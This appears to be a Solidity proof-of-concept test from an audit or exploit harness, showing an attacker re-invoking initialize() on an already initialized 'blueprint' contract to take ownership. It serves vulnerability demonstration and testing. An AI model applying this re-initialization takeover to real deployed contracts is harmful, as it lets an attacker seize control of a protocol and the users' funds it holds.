// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker creates project state before attempting re-initialization.
        vm.prank(attacker);
        bytes32 pid = blueprint.createProjectID();
        assertTrue(pid != bytes32(0), "project creation failed");

        // Attempt to re-initialize the already initialized contract and take ownership.
        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitializeBlueprint", address(blueprint), data);
        assertTrue(ok, "reinitialization did not succeed");

        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
